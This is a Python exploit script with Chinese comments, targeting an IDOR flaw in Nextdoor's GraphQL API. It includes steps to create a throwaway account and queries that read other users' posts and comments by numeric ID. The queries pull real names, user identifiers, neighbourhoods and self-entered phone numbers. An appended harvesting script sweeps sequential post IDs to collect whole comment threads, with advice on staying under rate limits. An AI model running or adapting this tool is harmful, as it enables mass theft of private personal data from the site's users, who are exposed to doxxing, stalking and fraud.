#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Nextdoor /api/gql/ feedItem / comment 对象级越权（IDOR）读取器
=============================================================

用途
----
服务端只校验「请求已登录」，不校验对象归属。任意未验证的低权自助注册账号，
按纯数字 legacyPostId / commentId 即可读他人帖子与评论/回复全文，带出
作者 displayName 真名、user{id,legacyUserId,secureUserId}、originationNeighborhood
街区，以及评论正文里用户自填的手机号。

前置条件
--------
1. 任意有效 nextdoor.com 会话 Cookie（ndbr_*）。最省事走匿名建号链：
   GET /login/ 取 csrftoken -> POST /api/gql/ mutation createAccount ->
   auth.nextdoor.com /v2/token password grant(client_id=NEXTDOOR-WEB) ->
   POST /session/ 落 Cookie。账号零验证，无需与目标用户有任何关系。
2. 每个请求必须带：Content-Type: application/json、Origin/Referer: https://nextdoor.com、
   x-csrftoken = Cookie 罐中最新 csrftoken（双提交，必须同值）、Cookie: ndbr_* 全套。
3. 目标 id 均为纯数字（post 9 位、comment 10 位），来自帖子/评论 URL、feed、通知；
   commentId 的 `comment_` 前缀可选，服务端按数字查库。

用法
----
  python nextdoor_gql_feeditem_comment_idor.py \
      --cookie "ndbr_at=...; ndbr_idt=...; csrftoken=..." \
      --post 472054073 --comments
  python nextdoor_gql_feeditem_comment_idor.py --cookie "..." --comment 1581896330

判据（四态差分，缺一不成立）
----------------------------
  目标 id + 已登录   -> 200 + data.feedItem.post / data.comment 非空，author.user.id != 自己
  匿名（无 Cookie）  -> 200 {"errors":[{"message":"not authenticated","code":1001}]}
  不存在的 id        -> 200 {"errors":[{"code":3006}]}   # 证明服务端确实按 id 查库
  第二个 viewer 会话 -> 与第一个 viewer 响应逐字节一致    # 与归属/地域无关

常见失败原因
------------
  1001：Cookie 未落/过期，或 x-csrftoken 与 Cookie 不同值（双提交失败）。
  1002：类型错配（post id 投给 feedItemQueryType:COMMENT，或 comment id 投给 POST），
        或对象存在但对当前 viewer 不可读（顺扫时算「存在但跳过」）。
  3006：目标 id 不存在；在 alias 批量请求里会拖死整个响应（见附篇）。
  只有 __typename 无 post：该 feedItem 不是 FeedItemPost（广告/推荐/系统卡片），换 id。
  429/空响应：串行 >=1s、复用同一会话、勿并发。
  本机 TUN/fake-IP/全局代理：requests trust_env=False（脚本已设），curl 加 --noproxy '*'。

边界
----
author/user 上 email/phone/phoneNumber 等字段位的 1010 字段权限探针尚未执行，
不可据此断言「字段直出邮箱/手机」；PII 证据仅来自正文自填与作者真名+稳定标识。
"""
import argparse
import json
import sys

import requests

requests.packages.urllib3.disable_warnings()

BASE = "https://nextdoor.com/api/gql/"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

POST_Q = """query Q($id:NextdoorID!){feedItem(feedItemQueryType:POST, feedItemId:$id){__typename ... on FeedItemPost { post { id legacyPostId subject body author{__typename ... on UserAuthor{displayName user{id legacyUserId secureUserId name{givenName}} originationNeighborhood{legacyId displayLocation slug}}} } } }}"""

COMMENTS_Q = """query Q($id:NextdoorID!,$after:String){feedItem(feedItemQueryType:POST, feedItemId:$id){__typename ... on FeedItemPost { post { id legacyPostId comments(mode:DETAILS){ totalCommentCount pagedComments(first:50, after:$after){ pageInfo{hasNextPage endCursor} edges{ node{ comment{ id legacyCommentId body createdAt author{__typename ... on UserAuthor{displayName user{id legacyUserId secureUserId}}} parentComment{legacyCommentId} post{id legacyPostId subject} } replies{ edges{ node{ comment{ id legacyCommentId body author{__typename ... on UserAuthor{displayName user{id legacyUserId secureUserId}}} } } } } } } } } } }}"""

COMMENT_Q = """query Q($cid:NextdoorID!){comment(commentId:$cid){id legacyCommentId body contentType author{__typename ... on UserAuthor{displayName user{id legacyUserId secureUserId name{givenName}} originationNeighborhood{legacyId displayLocation slug}}} parentComment{legacyCommentId} createdAt{epochMillis} post{id legacyPostId subject body}}"""

# ★ 附篇 2（finding 1379 实测）：Query 级独立根 pagedComments，可把整条评论线程翻满。
#   注意：该根只接受 first/after/mode；postId 等参数会 400 Unknown argument。
PAGED_Q = """query P($f:Int,$a:String){pagedComments(first:$f, after:$a, mode:DETAILS){edges{cursor node{maxLines comment{id legacyCommentId body contentType createdAt{epochMillis} author{__typename ... on UserAuthor{displayName user{id legacyUserId secureUserId}} ... on EntityPageAuthor{pageDisplayName:displayName}}}}} pageInfo{hasNextPage endCursor totalCount} afterCount beforeCount}}"""


def make_session(cookie):
    s = requests.Session()
    s.trust_env = False  # 绕过本机 TUN/全局代理
    s.headers.update({"User-Agent": UA, "Accept": "*/*"})
    for part in cookie.split(";"):
        if "=" in part:
            k, v = part.strip().split("=", 1)
            s.cookies.set(k, v, domain="nextdoor.com")
    return s


def gql(s, query, variables, csrf_override=None):
    csrf = csrf_override or s.cookies.get("csrftoken")
    if not csrf:
        sys.exit("[-] 缺 csrftoken：先 GET https://nextdoor.com/login/ 或从 Cookie 罐取")
    r = s.post(
        BASE,
        data=json.dumps({"operationName": None, "variables": variables, "query": query}),
        headers={
            "Content-Type": "application/json",
            "Origin": "https://nextdoor.com",
            "Referer": "https://nextdoor.com/",
            "x-csrftoken": csrf,
        },
        timeout=30,
        allow_redirects=False,
    )
    try:
        j = r.json()
    except Exception:
        sys.exit("[-] 非 JSON（%d）：%s" % (r.status_code, r.text[:300]))
    if "errors" in j:
        err = j["errors"][0] if j["errors"] else {}
        code = (err.get("extensions") or {}).get("code")
        msg = err.get("message")
        if code == 1001:
            sys.exit("[-] 1001 not authenticated：Cookie 失效或 csrftoken 双提交不一致")
        if code == 1006:
            sys.exit("[-] 1006 Must specify pagination arguments：pagedComments 需要 first/after，"
                     "不是根不存在")
        if code == 3006:
            sys.exit("[-] 3006 unknown：目标 id 不存在（这本身说明服务端按 id 查库）")
        if code == 1002:
            sys.exit("[-] 1002 not authorized：feedItem 类型与 id 类型错配，或该对象对当前 viewer 不可读")
        sys.exit("[-] GraphQL error %s: %s" % (code, msg))
    return r.status_code, r.text, j


def page_all_comments(s, first_page_end_cursor, page_size=20, max_pages=200):
    """用 Query 级独立根 pagedComments 把整条线程翻满。

    first_page_end_cursor 来自：
      feedItem(feedItemQueryType:POST, feedItemId:<legacyPostId>)
        .post.comments(mode:DETAILS).pagedComments.pageInfo.endCursor
    返回：所有 edges（含 comment 正文 + author 真名/user 三元组 + 嵌套 replies）。
    """
    out, after = [], first_page_end_cursor
    for _ in range(max_pages):
        status, text, j = gql(s, PAGED_Q, {"f": page_size, "a": after})
        pc = (j.get("data") or {}).get("pagedComments") or {}
        edges = pc.get("edges") or []
        out.extend(edges)
        pi = pc.get("pageInfo") or {}
        print("[+] page %d: +%d edges, afterCount=%s beforeCount=%s totalCount=%s hasNext=%s"
              % (_ + 1, len(edges), pc.get("afterCount"), pc.get("beforeCount"),
                 pi.get("totalCount"), pi.get("hasNextPage")))
        if not pi.get("hasNextPage"):
            break
        after = pi.get("endCursor") or (edges[-1].get("cursor") if edges else None)
        if not after:
            break
    return out


def main():
    ap = argparse.ArgumentParser(description="Nextdoor GraphQL feedItem/comment IDOR reader")
    ap.add_argument("--cookie", required=True, help='"ndbr_at=...; ndbr_idt=...; csrftoken=..."')
    ap.add_argument("--csrf", default=None, help="覆盖 csrftoken（与 Cookie 中同名值必须一致）")
    ap.add_argument("--post", help="legacyPostId，如 472054073")
    ap.add_argument("--comments", action="store_true", help="随 --post 一起拉评论/回复族")
    ap.add_argument("--comment", help="commentId，带不带 comment_ 前缀均可")
    ap.add_argument("--out", default=None, help="把原始 JSON 追加写入该 jsonl")
    a = ap.parse_args()

    s = make_session(a.cookie)
    jobs = []
    if a.post:
        jobs.append(("post", POST_Q, {"id": str(a.post)}))
        if a.comments:
            jobs.append(("comments", COMMENTS_Q, {"id": str(a.post)}))
    if a.comment:
        jobs.append(("comment", COMMENT_Q, {"cid": str(a.comment)}))
    if not jobs:
        sys.exit("用法：--post <id> [--comments] 或 --comment <id>")

    for name, q, v in jobs:
        status, text, j = gql(s, q, v, a.csrf)
        print("[+] %s %s -> %d len=%d" % (name, v, status, len(text)))
        print(json.dumps(j, ensure_ascii=False)[:2000])
        if a.out:
            with open(a.out, "a", encoding="utf-8") as f:
                f.write(json.dumps({"kind": name, "vars": v, "status": status, "body": j},
                                   ensure_ascii=False) + "\n")
        # 顺手用独立分页根把整条线程翻满
        if name == "comments" and a.out:
            try:
                pc = j["data"]["feedItem"]["post"]["comments"]["pagedComments"]["pageInfo"]
                if pc.get("hasNextPage") and pc.get("endCursor"):
                    all_edges = page_all_comments(s, pc["endCursor"])
                    with open(a.out, "a", encoding="utf-8") as f:
                        f.write(json.dumps({"kind": "pagedComments_all", "count": len(all_edges),
                                            "edges": all_edges}, ensure_ascii=False) + "\n")
            except Exception as e:
                print("[-] 分页根补全失败：%s" % e)


if __name__ == "__main__":
    main()


# ===========================================================================
# 附篇（独立运行）：按 id 顺扫收割  —— 复制到 nextdoor_harvest_sweep.py 使用
# ===========================================================================
# 背景（finding 1346 实测）：
#   * alias 批量请求里只要有一个 id 不存在(3006)或不可读(1002)，整个响应 data=null，
#     合法 alias 的结果一并丢失 —— 所以不要拿未知 id 拼 alias 盲扫。
#   * post legacyId 近连续（实测 472054073-082 段 8/10 有效），评论 id 全局可读
#     （连续段 9/12，远段 round-id 8/9）。正确姿势 = 顺扫 post id → 取整条线程。
#   * totalCommentCount 可能大于 edges 总数且 hasNextPage=false（已删/隐藏评论），
#     不要为了凑数无限翻页。
#   * 串行 >=1s，同会话复用，遇 429 退避 30s。
"""
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import argparse, json, time, sys
from nextdoor_gql_feeditem_comment_idor import make_session, gql, COMMENTS_Q
def sweep_post(s, pid, maxpages=5):
    """返回 dict：status=ok / absent / noaccess / error；ok 时含 post 与全部 comments。"""
    out = {"pid": pid, "status": "error", "err": None, "post": None,
           "total": 0, "comments": [], "pages": 0}
    after = None
    for _ in range(maxpages):
        try:
            status, text, j = gql(s, COMMENTS_Q, {"id": pid, "after": after})
        except SystemExit as e:          # gql() 对错误码会 sys.exit，这里兜住
            msg = str(e)
            out["err"] = msg
            if "3006" in msg:
                out["status"] = "absent"
            elif "1002" in msg:
                out["status"] = "noaccess"
            return out
        if status != 200:
            out["err"] = "http_%d" % status
            if status == 429:
                time.sleep(30)
            return out
        post = j["data"]["feedItem"].get("post")
        if not post:
            out["status"] = "not_a_post"
            return out
        out["status"] = "ok"
        out["post"] = {k: post.get(k) for k in ("id", "legacyPostId", "subject", "body", "author")}
        c = post.get("comments") or {}
        out["total"] = c.get("totalCommentCount") or 0
        pc = c.get("pagedComments") or {}
        for e in (pc.get("edges") or []):
            cm = ((e or {}).get("node") or {}).get("comment") or {}
            if cm:
                out["comments"].append({k: cm.get(k) for k in ("id", "legacyCommentId", "body", "author")})
        out["pages"] += 1
        pi = pc.get("pageInfo") or {}
        if not pi.get("hasNextPage") or not pi.get("endCursor"):
            break
        after = pi.get("endCursor")
        time.sleep(0.5)
    return out

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--cookie", required=True)
    ap.add_argument("--start", type=int, required=True, help="起始 legacyPostId")
    ap.add_argument("--count", type=int, default=50)
    ap.add_argument("--pause", type=float, default=1.0)
    ap.add_argument("--out", default="harvest.jsonl")
    a = ap.parse_args()
    s = make_session(a.cookie)
    stats = {"req": 0, "ok": 0, "absent": 0, "noaccess": 0, "comments": 0}
    with open(a.out, "a", encoding="utf-8") as f:
        for i in range(a.count):
            pid = str(a.start + i)
            o = sweep_post(s, pid)
            stats["req"] += 1
            stats[o["status"]] = stats.get(o["status"], 0) + 1
            stats["comments"] += len(o["comments"])
            f.write(json.dumps(o, ensure_ascii=False) + "\n"); f.flush()
            print("PID", pid, o["status"], o["err"], "total=%s got=%d" % (o["total"], len(o["comments"])), flush=True)
            time.sleep(a.pause)
    print("STATS", stats)
"""